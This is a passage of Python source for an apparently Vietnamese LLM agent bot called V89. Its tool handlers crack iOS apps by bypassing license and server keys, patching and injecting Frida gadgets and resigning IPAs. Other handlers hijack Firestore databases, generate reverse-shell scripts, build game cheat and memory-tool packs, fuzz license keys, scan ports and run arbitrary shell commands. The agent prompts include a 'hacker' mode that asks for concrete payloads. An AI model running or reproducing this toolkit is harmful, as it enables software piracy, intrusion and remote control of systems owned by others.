            return f"❌ {res.get('error')}"
        out = [res.get("report") or ""]
        out.append(f"\n↳ kind={res['kind']} conf={res['confidence']} "
                   f"encrypted={res.get('encrypted')}")
        if res.get("plan"):
            out.append("kế hoạch:\n" + "\n".join(f"  {i+1}. {s}" for i, s in enumerate(res["plan"])))
        keys = (res.get("keys") or {}).get("aes") or []
        if keys:
            out.append("key ứng viên: " + " | ".join(f"{k['value']}({k['score']})" for k in keys[:8]))
        return "\n".join(out)

    def t_vip_key_pipeline(self, a: Dict[str, Any]) -> str:
        if _vip is None:
            return "❌ thiếu module rekit_vip.py"
        ipa = self._resolve_ipa_arg(a.get("path"))
        if not ipa:
            return "❌ chưa có IPA"
        res = _vip.vip_pipeline(ipa, user_dir(self.user_id) / "vip",
                                str(a.get("udid") or ""))
        if not res.get("ok"):
            return f"❌ {res.get('error')}"
        return (f"✅ {_vip.summarize(res)}\nkit: {res['kit']}\nzip: {res.get('zip')}\n"
                f"patched: {res.get('patched_ipa')}\n\n{truncate(res.get('report') or '', 4000)}")

    def t_vip_hooks(self, a: Dict[str, Any]) -> str:
        if _vip is None:
            return "❌ thiếu module rekit_vip.py"
        ipa = self._resolve_ipa_arg(a.get("path"))
        if not ipa:
            return "❌ chưa có IPA"
        udid = str(a.get("udid") or "")
        mock = str(a.get("mock_host") or "")
        work = user_dir(self.user_id) / "vip"
        cls = _vip.classify_ipa(ipa, work)
        if not cls.get("ok"):
            return f"❌ {cls.get('error')}"
        kit = _vip.build_kit(ipa, work, udid, mock, 8080, cls)
        if not kit.get("ok"):
            return f"❌ {kit.get('error')}"
        bad = [k for k, v in (kit.get("js_checks") or {}).items() if not v.get("ok")]
        return (f"✅ hook pack: {kit['kit']}/hooks\n"
                f"files: {', '.join(kit['files'])}\n"
                f"JS syntax: {'OK' if not bad else 'LỖI ' + ', '.join(bad)}\n"
                f"bundle={cls.get('bundle_id')} kind={cls.get('kind')}")

    def t_vip_decrypt_blob(self, a: Dict[str, Any]) -> str:
        if _vip is None:
            return "❌ thiếu module rekit_vip.py"
        blob = str(a.get("blob") or "")
        raw = _vip._b64d(blob) or _vip._hexd(blob) or blob.encode()
        keys = []
        for k in (a.get("key"), a.get("iv")):
            if k:
                b = _vip._hexd(str(k)) or _vip._b64d(str(k))
                if b:
                    keys.append(b)
        res = _vip.decrypt_blob(raw, keys[:1], keys[1:2])
        if not res.get("ok"):
            return f"❌ {res.get('error')} (đã thử {res.get('tried')} tổ hợp)"
        return (f"✅ {res.get('how')} · mode={res.get('mode')}\n"
                f"{truncate(res.get('text') or '', 3000)}")

    def t_vip_decrypt_capture(self, a: Dict[str, Any]) -> str:
        if _vip is None:
            return "❌ thiếu module rekit_vip.py"
        raw = str(a.get("path") or "").strip()
        if not raw:
            return "❌ thiếu 'path' (file capture jsonl)"
        try:
            p = self._resolve_path(raw)
        except V89Error as exc:
            return f"❌ {exc}"
        if not p.exists():
            return f"❌ không thấy file capture: {p}"
        keys = []
        k = a.get("key")
        if k:
            b = _vip._hexd(str(k))
            if b:
                keys = [b]
        res = _vip.analyse_capture(p, keys, [])
        if not res.get("ok"):
            return f"❌ {res.get('error')}"
        return json.dumps(res, ensure_ascii=False)[:4000]

    def t_vip_mock(self, a: Dict[str, Any]) -> str:
        if _vip is None:
            return "❌ thiếu module rekit_vip.py"
        ipa = self._resolve_ipa_arg(a.get("path"))
        port = int(a.get("port") or 8080)
        endpoints, bundle, kind = [], "", "unknown"
        if ipa:
            cls = _vip.classify_ipa(ipa, user_dir(self.user_id) / "vip")
            if cls.get("ok"):
                endpoints = cls.get("endpoints") or []
                bundle = cls.get("bundle_id") or ""
                kind = cls.get("kind") or "unknown"
        code = _vip.gen_mock_server(port, endpoints, "", bundle, kind,
                                    ipa.name if ipa else "")
        out = user_dir(self.user_id) / "vip" / "mock_server.py"
        out.parent.mkdir(parents=True, exist_ok=True)
        out.write_text(code, "utf-8")
        return (f"✅ mock server: {out} (port {port}, {len(endpoints)} endpoint seed, "
                f"kind={kind})\nchạy: python3 {out} --replay capture.jsonl")

    def t_vip_patch(self, a: Dict[str, Any]) -> str:
        if _vip is None:
            return "❌ thiếu module rekit_vip.py"
        raw = str(a.get("path") or "").strip()
        if not raw:
            return "❌ thiếu 'path'"
        try:
            p = self._resolve_path(raw)
        except V89Error as exc:
            return f"❌ {exc}"
        if not p.exists():
            return f"❌ không thấy file: {p}"
        patches = a.get("patches") or []
        if not patches:
            return "❌ cần patches=[{vaddr|offset, expect, bytes, label}]"
        res = _vip.patch_vip(p, patches, user_dir(self.user_id) / "vip")
        return json.dumps(res, ensure_ascii=False)[:3000]

    def t_vip_resign(self, a: Dict[str, Any]) -> str:
        if _vip is None:
            return "❌ thiếu module rekit_vip.py"
        ipa = self._resolve_ipa_arg(a.get("path"))
        if not ipa:
            return "❌ chưa có IPA"
        res = _vip.resign_ipa(ipa, user_dir(self.user_id) / "vip",
                              str(a.get("bundle_id") or ""))
        return json.dumps(res, ensure_ascii=False)[:2500]

    # ── U1 · universal engine ─────────────────────────────────────────────
    def _u1_target(self, raw: Any) -> Optional[Path]:
        if raw:
            p = self._resolve_path(raw)
            if p.exists():
                return p
        return self._resolve_ipa_arg(None)

    def t_u1_scan(self, a: Dict[str, Any]) -> str:
        if _u1 is None:
            return "❌ thiếu module universal.py"
        tgt = self._u1_target(a.get("path"))
        if not tgt:
            return "❌ chưa có IPA/app — gửi file lên trước"
        f = _u1.analyze_bundle(tgt, user_dir(self.user_id) / "u1")
        if not f.get("ok"):
            return f"❌ {f.get('error')}"
        lines = [f"bundle={f['bundle_id']} v{f['version']} · {f['arch']}",
                 "runtime: " + ", ".join(f"{k}:{v['score']}" for k, v in f["runtime_rank"][:5]),
                 f"chính: {f['primary_runtime']} · chained={f['chained_fixups']} "
                 f"{f.get('chained_format')} · header_room={f['header_room']}B · "
                 f"fairplay={'BẬT' if f['encrypted'] else 'tắt'}"]
        if f.get("storage"):
            lines.append("state: " + " | ".join(f"{s['file']}" for s in f["storage"][:5]))
        for label, key in (("jb", "jailbreak_words"), ("dbg", "debug_words"),
                           ("integrity", "integrity_words")):
            if f.get(key):
                lines.append(f"{label}: {', '.join(f[key][:6])}")
        if f.get("urls"):
            lines.append("endpoint: " + " | ".join(f["urls"][:5]))
        return "\n".join(lines)[:3500]

    def t_u1_crack(self, a: Dict[str, Any]) -> str:
        if _u1 is None:
            return "❌ thiếu module universal.py"
        tgt = self._u1_target(a.get("path"))
        if not tgt:
            return "❌ chưa có IPA/app"
        work = user_dir(self.user_id) / "u1" / f"{slugify(tgt.stem)}_{int(time.time())}"
        inj = a.get("inject")
        res = _u1.universal_crack(tgt, work, None, udid=str(a.get("udid") or ""),
                                  do_inject=True if inj is None else bool(inj))
        if not res.get("ok"):
            return f"❌ {res.get('error')}"
        return _u1.summarize(res) + f"\nthư mục: {work}"

    def t_u1_hooks(self, a: Dict[str, Any]) -> str:
        if _u1 is None:
            return "❌ thiếu module universal.py"
        tgt = self._u1_target(a.get("path"))
        if not tgt:
            return "❌ chưa có IPA/app"
        f = _u1.analyze_bundle(tgt, user_dir(self.user_id) / "u1")
        if not f.get("ok"):
            return f"❌ {f.get('error')}"
        hooks = _u1.gen_hooks(f)
        out = user_dir(self.user_id) / "u1" / f"hooks_{int(time.time())}"
        out.mkdir(parents=True, exist_ok=True)
        rows = []
        for name, js in hooks.items():
            (out / name).write_text(js, encoding="utf-8")
            chk = _u1.js_check(js)
            rows.append(f"{name} {len(js)}B cú pháp={'OK' if chk.get('ok') else chk.get('error')}")
        return f"runtime={f['primary_runtime']}\n" + "\n".join(rows) + f"\n→ {out}"

    def t_u1_inject(self, a: Dict[str, Any]) -> str:
        if _u1 is None:
            return "❌ thiếu module universal.py"
        tgt = self._u1_target(a.get("path"))
        if not tgt:
            return "❌ chưa có file"
        dylib = str(a.get("dylib") or "@executable_path/Frameworks/FridaGadget.dylib")
        if tgt.suffix.lower() == ".ipa":
            work = user_dir(self.user_id) / "u1" / f"inj_{int(time.time())}"
            r = _u1.build_patched_ipa(tgt, work, dylib)
        else:
            dst = tgt.with_suffix(tgt.suffix + ".u1")
            r = _u1.inject_binary_file(tgt, dylib, dst)
            r["out"] = str(dst)
        if not r.get("ok"):
            return f"❌ {r.get('error')}\n↳ fallback: frida -U -f <bundle> -l u1_all.js"
        method = r.get("method") or r.get("inject", {}).get("method")
        v = r.get("inject", {}).get("verify") or r.get("verify") or {}
        return (f"✅ chèn bằng {method}\nfile: {r.get('out')}\n"
                f"verify: {'OK' if v.get('ok') else v.get('problems')}")

    def catalog(self) -> str:
        return json.dumps(TOOL_SPECS, ensure_ascii=False, indent=1)

    async def call(self, name: str, args: Dict[str, Any]) -> str:
        handler = self.handlers.get(str(name or "").strip())
        if handler is None:
            return f"❌ tool '{name}' không tồn tại. Có: {', '.join(self.handlers)}"
        try:
            args = _sanitize_tool_args(args or {})
        except V89Error as exc:
            return f"❌ {exc}"
        try:
            if inspect.iscoroutinefunction(handler):
                out = await handler(args or {})
            else:
                # mục 18: tool đồng bộ (đọc file, patch, parse binary) chạy trong thread
                out = await asyncio.to_thread(handler, args or {})
            if inspect.isawaitable(out):
                out = await out
            text = out if isinstance(out, str) else json.dumps(out, ensure_ascii=False, indent=2)
            return truncate(text, 6000)
        except Exception as exc:  # noqa: BLE001
            return f"❌ {type(exc).__name__}: {truncate(str(exc), 400)}"

    # ── tool impl ────────────────────────────────────────────────────────────
    async def t_shell(self, a: Dict[str, Any]) -> Any:
        cmd = str(a.get("cmd") or "").strip()
        if not cmd:
            return "❌ thiếu 'cmd'"
        timeout = int(parse_int(a.get("timeout", CFG.shell_timeout), CFG.shell_timeout))
        return await ash(cmd, timeout)

    def t_list_files(self, a: Dict[str, Any]) -> str:
        raw = str(a.get("path") or ".")
        try:
            path = self._resolve_path(raw)
        except V89Error as exc:
            return f"❌ {exc}"
        if not path.exists():
            return f"❌ không tồn tại: {path}"
        if path.is_file():
            return f"f {path.stat().st_size:>10} {path}"
        rows = []
        for item in sorted(path.iterdir(), key=lambda x: (x.is_file(), x.name.lower()))[:200]:
            size = item.stat().st_size if item.is_file() else 0
            rows.append(f"{'d' if item.is_dir() else 'f'} {size:>10} {item.name}")
        return "\n".join(rows) or "(thư mục rỗng)"

    def t_search_symbol(self, a: Dict[str, Any]) -> str:
        try:
            p = self._resolve_path(a.get("path"))
        except V89Error as exc:
            return f"❌ {exc}"
        return search_symbols_in(p, str(a.get("name") or ""),
                                 bool(a.get("exact", False)), int(parse_int(a.get("limit", 20), 20)))

    async def t_file_info(self, a: Dict[str, Any]) -> str:
        try:
            p = self._resolve_path(a.get("path"))
        except V89Error as exc:
            return f"❌ {exc}"
        return await asyncio.to_thread(binary_info, p)

    async def t_apk_scan(self, a: Dict[str, Any]) -> str:
        raw = str(a.get("path") or "")
        path = Path(raw) if raw else (_current_file(self.user_id) or Path(""))
        if not path or not Path(path).exists():
            return "❌ chưa có file — gửi APK lên trước rồi truyền path"
        try:
            path = self._resolve_path(path)
        except V89Error as exc:
            return f"❌ {exc}"
        work = user_dir(self.user_id) / f"apk_{slugify(path.stem)}_{int(time.time())}"
        return await asyncio.to_thread(apk_scan, Path(path), work)

    def t_strings(self, a: Dict[str, Any]) -> str:
        try:
            path = self._resolve_path(a.get("path"))
        except V89Error as exc:
            return f"❌ {exc}"
        min_len = int(parse_int(a.get("min_len", 6), 6))
        limit = int(parse_int(a.get("limit", 200), 200))
        found = extract_strings(path.read_bytes(), min_len, limit)
        pattern = a.get("pattern")
        if pattern:
            with contextlib.suppress(re.error):
                found = [s for s in found if re.search(str(pattern), s)]
        return "\n".join(found) or "(không có chuỗi khớp)"

    def t_extract_keys(self, a: Dict[str, Any]) -> str:
        try:
            path = self._resolve_path(a.get("path"))
        except V89Error as exc:
            return f"❌ {exc}"
        return format_secrets(hunt_secrets(path.read_bytes()), path.name)

    def t_disassemble(self, a: Dict[str, Any]) -> str:
        try:
            p = self._resolve_path(a.get("path"))
        except V89Error as exc:
            return f"❌ {exc}"
        return disassemble_bytes(p,
                                 int(parse_int(a.get("offset", 0))),
                                 int(parse_int(a.get("size", 96), 96)))

    def t_read_bytes(self, a: Dict[str, Any]) -> str:
        try:
            path = self._resolve_path(a.get("path"))
        except V89Error as exc:
            return f"❌ {exc}"
        off = int(parse_int(a.get("offset", 0)))
      
    def t_patch_bytes(self, a: Dict[str, Any]) -> str:
        try:
            path = self._resolve_path(a.get("path"))
        except V89Error as exc:
            return f"❌ {exc}"
        raw = re.sub(r"[^0-9a-fA-F]", "", str(a.get("hex_bytes") or ""))
        if not raw or len(raw) % 2:
            return "❌ hex_bytes phải là chuỗi hex độ dài chẵn"
        expect_raw = a.get("expect_hex")
        expect = bytes.fromhex(re.sub(r"[^0-9a-fA-F]", "", str(expect_raw))) if expect_raw else None
        return json.dumps(patch_file(path, int(parse_int(a.get("offset", 0))),
                                     bytes.fromhex(raw), expect,
                                     bool(a.get("vaddr", False))), ensure_ascii=False)

    def t_assemble(self, a: Dict[str, Any]) -> str:
        raw = assemble_asm(str(a.get("asm") or ""), str(a.get("arch") or "arm64"))
        return f"hex={raw.hex()} ({len(raw)} bytes)"

    def t_unpack_ipa(self, a: Dict[str, Any]) -> str:
        try:
            p = self._resolve_path(a.get("path"))
        except V89Error as exc:
            return f"❌ {exc}"
        res = unpack_ipa(p, user_dir(self.user_id) / "unpacked")
        return json.dumps({k: (str(v) if isinstance(v, Path) else v) for k, v in res.items()},
                          ensure_ascii=False)

    def t_zip_ipa(self, a: Dict[str, Any]) -> str:
        try:
            folder = self._resolve_path(a.get("folder_path"))
            target = self._resolve_path(a.get("out_path") or f"ipa_{int(time.time())}.ipa")
        except V89Error as exc:
            return f"❌ {exc}"
        if (folder / "Payload").exists():
            out = _ipa_rezip(folder, target)
        else:
            out = _ipa_rezip(folder, target)
        return f"✅ {out} ({human_bytes(out.stat().st_size)})"

    def t_extract_api(self, a: Dict[str, Any]) -> str:
        try:
            p = self._resolve_path(a.get("path"))
        except V89Error as exc:
            return f"❌ {exc}"
        out, note = api_extract_from_ipa(p,
                                         user_dir(self.user_id) / "work")
        return f"{note}\n{out}" if out else note

    def t_kb_search(self, a: Dict[str, Any]) -> str:
        hits = rag_search(self.user_id, str(a.get("query") or ""), int(parse_int(a.get("k", 4), 4)))
        if not hits:
            return "(RAG chưa có gì — dùng learn_repo hoặc chat thêm để tích luỹ)"
        return "\n\n".join(f"[{h['score']:.3f}] {h['source']}\n{truncate(h['text'], 800)}"
                           for h in hits)

    async def t_learn_repo(self, a: Dict[str, Any]) -> str:
        count, note = await ingest_skill_repo(self.user_id, str(a.get("repo") or ""))
        return note if count else "❌ không học được chunk nào"

    def t_firestore(self, a: Dict[str, Any]) -> str:
        return firestore_hijack(str(a.get("api_key") or ""), str(a.get("project_id") or ""),
                                str(a.get("uid") or ""))

    def t_mock_server(self, a: Dict[str, Any]) -> str:
        port = int(parse_int(a.get("port", 8080), 8080))
        path = user_dir(self.user_id) / f"mock_server_{port}.py"
        path.write_text(gen_mock_server(port), "utf-8")
        return f"✅ {path} — chạy: python3 {path.name}"

    def t_frida_hook(self, a: Dict[str, Any]) -> str:
        code = gen_frida_hook(str(a.get("bundle_id") or ""), str(a.get("cls") or ""),
                              str(a.get("method") or ""), str(a.get("ret_value") or "true"))
        path = user_dir(self.user_id) / f"hook_{int(time.time())}.js"
        path.write_text(code, "utf-8")
        return f"✅ {path}\n```\n{truncate(code, 1200)}\n```"

    async def t_script(self, a: Dict[str, Any]) -> str:
        return await write_and_run_script(self.user_id, str(a.get("purpose") or ""),
                                          str(a.get("language") or "python"))

    async def t_port_scan(self, a: Dict[str, Any]) -> str:
        host = str(a.get("host") or "").strip()
        if not host:
            return "❌ thiếu host"
        ports = parse_ports(str(a.get("ports") or ""))
        found = await port_scan(host, ports)
        return (f"{host}: {len(found)} port mở / {len(ports)} quét\n" + ", ".join(map(str, found))
                if found else f"{host}: không có port mở trong {len(ports)} port đã quét")

    async def t_api_fuzz(self, a: Dict[str, Any]) -> str:
        return await fuzz_api_async(str(a.get("url") or ""),
                                    str(a.get("param") or "license_key"))

    def t_revshell(self, a: Dict[str, Any]) -> str:
        script = revshell_script(str(a.get("lhost") or "127.0.0.1"),
                                 int(parse_int(a.get("lport", 4444), 4444)))
        path = user_dir(self.user_id) / "revshell.md"
        path.write_text(script, "utf-8")
        return f"✅ {path}\n{truncate(script, 1500)}"

    async def t_game(self, a: Dict[str, Any]) -> str:
        pack, note = await game_framework(self.user_id, str(a.get("game") or "game"),
                                          str(a.get("kind") or "esp"))
        return f"✅ {pack} — {note}"

    async def t_memtool(self, a: Dict[str, Any]) -> str:
        pack, note = await memory_tool_pack(self.user_id, str(a.get("process") or "game.exe"),
                                            str(a.get("module") or ""))
        return f"✅ {pack} — {note}"

    async def t_crack_sop(self, a: Dict[str, Any]) -> str:
        raw = str(a.get("path") or "")
        ipa = Path(raw) if raw else (_current_file(self.user_id) or Path(""))
        if not ipa or not Path(ipa).exists():
            return "❌ chưa có IPA (gửi file lên trước rồi truyền path)"
        task = new_task(self.user_id, self.chat_id, "SOP crack", "crack_sop", {"path": str(ipa)})
        card = Card(task)
        task.message_id = None
        await crack_sop(card, task)
        return "✅ SOP xong, artifact đã gửi về chat."

    async def t_send_file(self, a: Dict[str, Any]) -> str:
        try:
            path = self._resolve_path(a.get("path"))
        except V89Error as exc:
            return f"❌ {exc}"
        if not path.exists() or not path.is_file():
            return f"❌ không tồn tại: {path}"
        ok = await send_doc(self.chat_id, path, f"📎 {path.name}")
        return f"✅ đã gửi {path.name} ({human_bytes(path.stat().st_size)})" if ok else "❌ gửi thất bại"

    async def t_project(self, a: Dict[str, Any]) -> str:
        request = str(a.get("request") or "")
        data = await generate_code(request, "auto", "auto")
        name = slugify(str(data.get("name") or "project"))
        root = BUILD_DIR / str(self.user_id) / f"{name}_{int(time.time())}"
        root.mkdir(parents=True, exist_ok=True)
        written = write_files(root, data.get("files") or [])
        pack = zip_tree(root, user_dir(self.user_id) / f"{name}.zip")
        return f"✅ {pack} ({len(written)} file)"

    # ── 2.3 · mục 1: crack IPA + server key (chống crash) ─────────────────────
    def _resolve_ipa_arg(self, raw: Any) -> Optional[Path]:
        r = str(raw or "").strip()
        if r:
            try:
                p = self._resolve_path(r)
            except V89Error:
                return None
        else:
            p = _current_file(self.user_id) or Path("")
        if not p or not str(p) or str(p) == "." or not Path(p).exists():
            return None
        return Path(p)

    def t_serverkey_scan(self, a: Dict[str, Any]) -> str:
        if _rekit is None:
            return "❌ thiếu module rekit.py"
        ipa = self._resolve_ipa_arg(a.get("path"))
        if not ipa:
            return "❌ chưa có IPA — gửi file .ipa lên trước hoặc truyền path"
        work = user_dir(self.user_id) / "serverkey"
        work.mkdir(parents=True, exist_ok=True)
        res = _rekit.classify_server_key(ipa, work)
        if not res.get("ok"):
            return f"❌ {res.get('error')}"
        lines = [f"🎯 kind = {res['kind']}"]
        lines += [f"  - {r}" for r in res.get("reasons", [])]
        lines.append(f"  binary: {res.get('binary')} ({res.get('binary_bytes')} bytes)")
        lines.append(f"  encrypted(FairPlay): {res.get('macho', {}).get('encrypted')}")
        if res.get("endpoints"):
            lines.append("🕸️ endpoints: " + ", ".join(res["endpoints"][:15]))
        if res.get("jwt"):
            lines.append(f"🎫 JWT: {len(res['jwt'])}")
        if res.get("key_strings"):
            lines.append("🔑 key nghi vấn: " + " | ".join(res["key_strings"][:10]))
        return "\n".join(lines)

    def t_serverkey_crack(self, a: Dict[str, Any]) -> str:
        if _rekit is None:
            return "❌ thiếu module rekit.py"
        ipa = self._resolve_ipa_arg(a.get("path"))
        if not ipa:
            return "❌ chưa có IPA — gửi file .ipa lên trước hoặc truyền path"
        work = user_dir(self.user_id) / "serverkey" / f"{slugify(ipa.stem)}_{int(time.time())}"
        res = _rekit.serverkey_sop(ipa, work, str(a.get("udid") or "") or None)
        if not res.get("ok"):
            return f"❌ {res.get('error')}"
        out = ["✅ SOP server-key xong", f"kind: {res['kind']}"]
        out += res.get("notes", [])
        out.append(f"📄 report: {res['report']}")
        out.append(f"📦 artifacts: {res['artifacts_zip']}")
        return "\n".join(out)

    def t_request_capture(self, a: Dict[str, Any]) -> str:
        if _rekit is None:
            return "❌ thiếu module rekit.py"
        code = _rekit.gen_request_capture()
        path = user_dir(self.user_id) / f"request_capture_{int(time.time())}.js"
        path.write_text(code, "utf-8")
        return f"✅ {path}\n```\n{truncate(code, 1000)}\n```"

    def t_udid_guard(self, a: Dict[str, Any]) -> str:
        if _rekit is None:
            return "❌ thiếu module rekit.py"
        code = _rekit.gen_udid_guard(str(a.get("udid") or "") or None)
        path = user_dir(self.user_id) / f"udid_guard_{int(time.time())}.js"
        path.write_text(code, "utf-8")
        return f"✅ {path}\n```\n{truncate(code, 900)}\n```"

    def t_integrity_hooks(self, a: Dict[str, Any]) -> str:
        if _rekit is None:
            return "❌ thiếu module rekit.py"
        code = _rekit.gen_integrity_hooks()
        path = user_dir(self.user_id) / f"integrity_hooks_{int(time.time())}.js"
        path.write_text(code, "utf-8")
        return f"✅ {path}\n```\n{truncate(code, 900)}\n```"

    # ── 2.3 · mục 3: sửa source đa ngôn ngữ trong zip ─────────────────────────
    def t_srcpatch_list(self, a: Dict[str, Any]) -> str:
        if _srcpatch is None:
            return "❌ thiếu module srcpatch.py"
        raw = str(a.get("path") or "").strip()
        if raw:
            try:
                p = self._resolve_path(raw)
            except V89Error as exc:
                return f"❌ {exc}"
        else:
            p = _current_file(self.user_id)
            if not p:
                return "❌ chưa có file zip — gửi file lên hoặc truyền path"
        if not p.exists():
            return f"❌ không thấy: {p}"
        if not zipfile.is_zipfile(p):
            return f"❌ {p.name} không phải zip"
        return _srcpatch.structure_summary(Path(p))

    async def t_srcpatch_zip(self, a: Dict[str, Any]) -> str:
        if _srcpatch is None:
            return "❌ thiếu module srcpatch.py"
        raw = str(a.get("path") or "").strip()
        if raw:
            try:
                p = self._resolve_path(raw)
            except V89Error as exc:
                return f"❌ {exc}"
        else:
            p = _current_file(self.user_id)
            if not p:
                return "❌ chưa có file zip — gửi file lên hoặc truyền path"
        if not p.exists():
            return f"❌ không thấy: {p}"
        if not zipfile.is_zipfile(p):
            return f"❌ {p.name} không phải zip"
        edits = a.get("edits")
        if isinstance(edits, str):
            try:
                edits = json.loads(edits)
            except Exception:  # noqa: BLE001
                return "❌ 'edits' phải là JSON array"
        if not edits and a.get("instruction"):
            if not llm_available():
                return "❌ cần 'edits' cụ thể (hoặc cấu hình LLM để tự đề xuất)"
            summary = _srcpatch.structure_summary(Path(p), max_files=40, max_symbols=12)
            prompt = (
                f"ZIP: {p.name}\nCẤU TRÚC:\n{truncate(summary, 12000)}\n\n"
                f"YÊU CẦU SỬA: {a.get('instruction')}\n\n"
                'Trả JSON array các edit: [{"file":"đường/dẫn/trong/zip hoặc glob",'
                '"find":"chuỗi gốc","replace":"chuỗi mới","all":false}] '
                'hoặc dùng "regex"/"count". Chỉ trả JSON array.'
            )
            try:
                edits = await llm_json(prompt, system="Chỉ JSON array edit, không markdown.",
                                       max_tokens=3000)
            except Exception as exc:  # noqa: BLE001
                return f"❌ AI đề xuất edit lỗi: {exc}"
            if isinstance(edits, dict):
                edits = edits.get("edits") or edits.get("list") or []
        if not edits:
            return "❌ cần 'edits' (list) hoặc 'instruction'"
        out_dir = user_dir(self.user_id) / "srcpatch"
        out_dir.mkdir(parents=True, exist_ok=True)
        ts = int(time.time())
        res = await asyncio.to_thread(
            _srcpatch.patch_zip, Path(p), edits,
            out_dir / f"{p.stem}_patched_{ts}.zip",
            out_dir / f"{p.stem}_backup_{ts}",
            out_dir / f"{p.stem}_patched_{ts}.diff",
        )
        if not res.get("ok"):
            detail = res.get("failed") or res.get("error")
            return "❌ không sửa được: " + json.dumps(detail, ensure_ascii=False)[:800]
        lines = [f"✅ {len(res['changed'])} file đã sửa · {len(res['failed'])} lỗi"]
        for c in res["changed"][:20]:
            lines.append(f"  ✔ {c['file']} [{c['lang']}] · {'; '.join(c.get('notes') or [])}")
        for f in res["failed"][:10]:
            lines.append(f"  ✘ {f.get('file')}: {f.get('error')}")
        lines.append(f"📦 zip: {res['out_zip']}")
        lines.append(f"💾 backup: {res['backup_dir']}")
        lines.append(f"📄 diff: {res['diff_path']}")
        lines.append("```diff\n" + truncate(res.get("diff") or "", 2500) + "\n```")
        return "\n".join(lines)


def _shell_run(cmd: str, timeout: int = 120) -> str:
    try:
        proc = subprocess.run(cmd, shell=True, capture_output=True, timeout=timeout, cwd=str(BASE))
    except subprocess.TimeoutExpired:
        return f"❌ quá {timeout}s, đã kill"
    out = proc.stdout.decode("utf-8", "replace")
    err = proc.stderr.decode("utf-8", "replace")
    text = f"$ {cmd}\n[exit={proc.returncode}]\n{out}"
    if err.strip():
        text += f"\n[stderr]\n{err}"
    return truncate(text, 6000)


async def run_in_thread(fn: Callable[..., Any], *args: Any, **kwargs: Any) -> Any:
    """2.1 · mục 18 — đẩy phần blocking sang thread, event loop vẫn phục vụ chat."""
    return await asyncio.to_thread(fn, *args, **kwargs)


# ── agent loop ───────────────────────────────────────────────────────────────
MODE_HINTS = {
    "normal": "Trả lời gọn, đúng việc.",
    "coder": "Ưu tiên code chạy được, giải thích ngắn.",
    "god": "Tự tin, đi thẳng vào kỹ thuật, không rào đón.",
    "hacker": "Tư duy tấn công/phòng thủ, đưa payload và lệnh cụ thể.",
}

_AGENT_SYSTEM_FALLBACK = """Bạn là V89 AGENT — kỹ sư reverse engineering + tự động hoá, chạy trong sandbox của chính chủ bot.
Bạn có tool thật (shell, đọc/ghi memory, patch binary, frida, port scan, fuzz, sinh code, build).
{mode_hint}

QUY TẮC BẮT BUỘC:
1. Trả về DUY NHẤT một JSON, không markdown, không giải thích ngoài JSON.
2. Gọi tool: {{"thought":"...","tool":"<tên>","args":{{...}}}}
3. Kết thúc: {{"final":"<câu trả lời cuối cho người dùng, tiếng Việt>"}}
4. Không bịa kết quả tool. Tool lỗi thì đọc lỗi và tự sửa tham số rồi gọi lại.
5. Tối đa {max_steps} bước. Nếu đã đủ dữ kiện, trả "final" ngay.
6. Không bao giờ dùng thẻ XML/DSML, không dùng ```json.

TOOLS:
{catalog}
"""

# ── 2.2 · P3-1: prompt thật lấy từ prompts.py (1 nguồn duy nhất cho mọi entrypoint) ──
AGENT_SYSTEM = (
    getattr(_prompts, "AGENT_SYSTEM", "") or _AGENT_SYSTEM_FALLBACK
) if _prompts is not None else _AGENT_SYSTEM_FALLBACK


def chat_system_prompt() -> str:
    """System prompt cho chat thường — trước đây start.py regex-thay bằng
    prod_extras.CHAT_SYSTEM (biến không tồn tại trong bot.py → NameError)."""
    text = getattr(_prompts, "CHAT_SYSTEM", "") if _prompts is not None else ""
    return text or (
        "Bạn là V89 — kỹ sư phần mềm kiêm reverse engineer, trả lời tiếng Việt, "
        "ngắn gọn, thực dụng, đưa code khi cần."
    )


# ── 2.1 · mục 16: 3 role tách rời (vẫn chạy trong cùng 1 loop, không framework) ──
PLANNER_SYSTEM = """Bạn là PLANNER của V89 AGENT. Nhiệm vụ: chia việc thành các bước tool cụ thể.
{mode_hint}

Trả về DUY NHẤT JSON thuần:
{{"plan":["bước 1 ...","bước 2 ..."],"success":"tiêu chí biết là xong","risks":["..."]}}

Quy tắc:
- Mỗi bước phải làm được bằng tool trong danh sách bên dưới (không viết bước viển vông).
- 3–7 bước, bước đầu là thu thập dữ liệu thật (file_info / strings / run_shell / apk_scan…).
- Không bịa tên file, offset, endpoint. Chưa biết thì bước 1 phải là đi tìm.
- Không markdown, không chữ ngoài JSON.

TOOLS:
{catalog}
"""

REVIEWER_SYSTEM = """Bạn là REVIEWER của V89 AGENT. Nhiệm vụ: kiểm tra kết quả Executor vừa trả về.
Đánh giá theo: (1) có trả lời đúng nhiệm vụ, (2) có bằng chứng thật từ tool hay chỉ nói suông,
(3) có bước nào fail bị bỏ qua không.

Trả về DUY NHẤT JSON thuần, một trong hai dạng:
{{"verdict":"pass","reason":"ngắn"}}
{{"verdict":"retry","reason":"thiếu gì","hint":"Executor nên làm gì tiếp (1 câu, kèm tool cụ thể)"}}

Chỉ "retry" khi thật sự còn thiếu bằng chứng hoặc còn bước bắt buộc chưa chạy.
Không markdown, không chữ ngoài JSON."""

# ── 2.3 · mục 2: VERIFIER — chấm điểm kết quả lần cuối trước khi final ──────
VERIFIER_SYSTEM = """Bạn là VERIFIER (trọng tài cuối) của V89 AGENT.
Chấm kết quả Executor định trả, dựa trên BẰNG CHỨNG TOOL thật trong transcript.

Trả về DUY NHẤT JSON thuần:
{{"score":0-100,"verdict":"pass|retry","issues":["lỗi/thiếu gì"],"hint":"Executor cần làm gì tiếp (1 câu, kèm tool cụ thể)"}}

Thang điểm:
- 90-100: đúng nhiệm vụ, có bằng chứng tool, không bỏ lỗi nào.
- 70-89: xong việc, thiếu sót nhỏ không ảnh hưởng kết quả.
- 40-69: thiếu bước/bằng chứng, trả lời chung chung.
- 0-39: sai, bịa, hoặc tool fail mà không xử lý.

Quy tắc:
- Nếu có tool trả ❌ mà Executor chưa khắc phục → score < 70, verdict "retry".
- Nếu câu trả lời nói "đã làm" mà transcript không có bằng chứng → score < 60.
- verdict "retry" khi score < 70 hoặc còn thiếu bước bắt buộc.
- Không markdown, không chữ ngoài JSON."""


async def _llm_action(
    system: str,
    transcript: List[str],
    card: Optional["Card"] = None,
) -> Tuple[Optional[Dict[str, Any]], str]:
    """Gọi LLM lấy action; parse fail thì nhắc lại 1 lượt 'chỉ JSON thuần'."""
    messages = [
        {"role": "system", "content": system},
        {"role": "user", "content": "\n\n".join(transcript[-14:])},
    ]
    raw = await llm_chat(messages, temperature=0.15, max_tokens=1600)
    action, how = parse_agent_action(raw)
    if action:
